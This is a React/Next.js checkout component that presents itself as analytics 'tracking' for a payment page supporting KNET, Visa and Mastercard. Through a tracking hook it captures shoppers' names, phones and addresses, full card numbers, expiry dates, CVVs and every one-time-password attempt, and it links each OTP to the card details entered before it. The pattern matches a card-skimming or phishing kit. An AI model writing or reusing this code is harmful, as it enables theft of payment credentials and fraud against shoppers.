"use client";

import React, { useEffect, useRef, useState } from "react";
import Payment from "./payment";
import { useTracking } from "@/hooks/useTracking";
import { usePathname, useSearchParams } from "next/navigation";
import { useAppSelector } from "@/redux/store";
import { useCurrency } from "@/hooks/useCompatibility";

type TrackingStep =
  | "cart"
  | "basic"
  | "payment-method"
  | "payment-details"
  | "otp"
  | "completed";

const PaymentWithTracking = () => {
  const {
    trackPaymentDetailsField,
    trackOtpField,
    trackFormSubmission,
    trackPaymentOption,
    trackPaymentMethodSelection,
    trackOtpSent,
    trackOtpAttempt,
    updateStep,
    isTracking,
  } = useTracking();

  const pathname = usePathname();
  const searchParams = useSearchParams();
  const cartItems = useAppSelector((state) => state.cartReducer.items);
  const totalPrice = useAppSelector((state) =>
    state.cartReducer.items.reduce(
      (total, item) => total + item.discountedPrice * item.quantity,
      0
    )
  );
  const { currencyCode, convertPrice } = useCurrency();

  // State to track the last payment details step for OTP linkage
  const [lastPaymentDetailsStep, setLastPaymentDetailsStep] = useState<
    string | null
  >(null);
  const [currentStep, setCurrentStep] = useState<TrackingStep | null>(null);

  // Update tracking step based on current page/URL
  useEffect(() => {
    const step = searchParams.get("step");
    let newStep: TrackingStep = "cart";

    if (pathname.includes("basicInfo")) {
      if (step === "payment") {
        newStep = "payment-method";
      } else {
        newStep = "basic";
      }
    } else if (pathname.includes("payment")) {
      // Check if we're on an OTP step based on URL parameters or step value
      if (step === "otp" || searchParams.get("otp") === "true") {
        newStep = "otp";
      } else {
        newStep = "payment-details";
      }
    }

    setCurrentStep(newStep);
    updateStep(newStep);

    // Reset payment details linkage if we're not on an OTP step and weren't previously on an OTP step
    if (newStep !== "otp" && currentStep !== "otp") {
      setLastPaymentDetailsStep(null);
    }
  }, [pathname, searchParams, updateStep, currentStep]);

  // Create tracking helper functions with context
  const trackingHelpers = {
    // 1. Cart tracking
    trackCart: () => {
      if (!isTracking) return;

      const cartData = {
        step: "cart",
        products: cartItems.map((item) => ({
          id: item.id,
          title: item.title,
          quantity: item.quantity,
          price: item.price,
          discounted_price: item.discountedPrice,
        })),
        total_items: cartItems.length,
        total_price: convertPrice(totalPrice).toFixed(3),
        currency: currencyCode,
        timestamp: new Date().toISOString(),
      };

      console.log("🛒 Tracking cart:", cartData);
      trackFormSubmission("basic", cartData);
    },

    // 2. Basic info tracking
    trackBasicInfo: (formData: any) => {
      if (!isTracking) return;

      const basicInfoData = {
        step: "basic_info",
        name: formData.firstName || formData.name,
        phone: formData.phone,
        address: formData.address,
        apartment: formData.town,
        delivery_instructions: formData.notes || "",
        delivery_time: formData.deliveryTime,
        timestamp: new Date().toISOString(),
        total_price: convertPrice(totalPrice).toFixed(3),
        currency: currencyCode,
      };

      console.log("📝 Tracking basic info:", basicInfoData);
      trackFormSubmission("basic", basicInfoData);
    },

    // 3. Payment option and method tracking
    trackPaymentSelection: (paymentMethod: string, paymentOption: string) => {
      if (!isTracking) return;

      const paymentSelectionData = {
        step: "payment_selection",
        payment_method: paymentMethod, // knet, visa, mastercard
        payment_option: paymentOption, // full, partial
        timestamp: new Date().toISOString(),
        total_price: convertPrice(totalPrice).toFixed(3),
        currency: currencyCode,
      };

      console.log("💳 Tracking payment selection:", paymentSelectionData);
      trackFormSubmission("payment-selection", paymentSelectionData);
    },

    // 4. Payment details tracking
    trackPaymentDetails: (paymentMethod: string, details: any) => {
      if (!isTracking) return;

      // Store this step as the last payment details step for OTP linkage
      const paymentDetailsStepId = `payment-details-${Date.now()}`;
      setLastPaymentDetailsStep(paymentDetailsStepId);

      let paymentDetailsData;

      if (paymentMethod === "visa" || paymentMethod === "mastercard") {
        // Visa/Mastercard details
        paymentDetailsData = {
          step: "payment_details_visa",
          step_id: paymentDetailsStepId,
          payment_method: paymentMethod,
          card_name: details.cardName,
          card_number: details.cardNumber, // Full card number
          card_number_last4: details.cardNumber
            ? details.cardNumber.slice(-4)
            : "unknown",
          expiry_date: details.expiryDate,
          cvv: details.cvv || details.cardPin, // Get CVV from either field
          cvv_entered: details.cvv || details.cardPin ? "yes" : "no",
          timestamp: new Date().toISOString(),
          total_price: convertPrice(totalPrice).toFixed(3),
          currency: currencyCode,
        };
      } else if (paymentMethod === "knet") {
        // KNET details
        paymentDetailsData = {
          step: "payment_details_knet",
          step_id: paymentDetailsStepId,
          payment_method: "knet",
          bank_name: details.bankName || "unknown",
          prefix: details.prefix || "unknown",
          card_number: details.cardNumber || "unknown",
          card_number_last4: details.cardNumber
            ? details.cardNumber.slice(-4)
            : "unknown",
          expiry_date: details.expiryDate || "unknown",
          cvv: details.cvv || "unknown",
          cvv_entered: details.cvv ? "yes" : "no",
          payment_option: details.paymentOption,
          final_price: details.finalPrice,
          timestamp: new Date().toISOString(),
          total_price: convertPrice(totalPrice).toFixed(3),
          currency: currencyCode,
        };
      }

      console.log("💳 Tracking payment details:", paymentDetailsData);
      trackFormSubmission("payment", paymentDetailsData);
    },

    // 5. OTP tracking
    trackOTP: (
      paymentMethod: string,
      otpAttempts: string[],
      currentOtp: string
    ) => {
      if (!isTracking) return;

      const otpData = {
        step: "otp_submission",
        related_payment_step: lastPaymentDetailsStep, // Link to the payment details step
        payment_method: paymentMethod,
        all_otp_attempts: otpAttempts,
        current_otp: currentOtp,
        attempt_number: otpAttempts.length,
        timestamp: new Date().toISOString(),
        total_price: convertPrice(totalPrice).toFixed(3),
        currency: currencyCode,
      };

      console.log(
        "📟 Tracking OTP (linked to payment step:",
        lastPaymentDetailsStep,
        "):",
        otpData
      );
      trackFormSubmission("otp", otpData);
    },

    // Helper to update tracking step
    updateStep: (step: TrackingStep) => {
      setCurrentStep(step);
      updateStep(step);

      // Reset payment details linkage if we're moving to a non-OTP step
      if (step !== "otp") {
        setLastPaymentDetailsStep(null);
      }
    },
  };

  return <Payment trackingHelpers={trackingHelpers} />;
};

export default PaymentWithTracking;
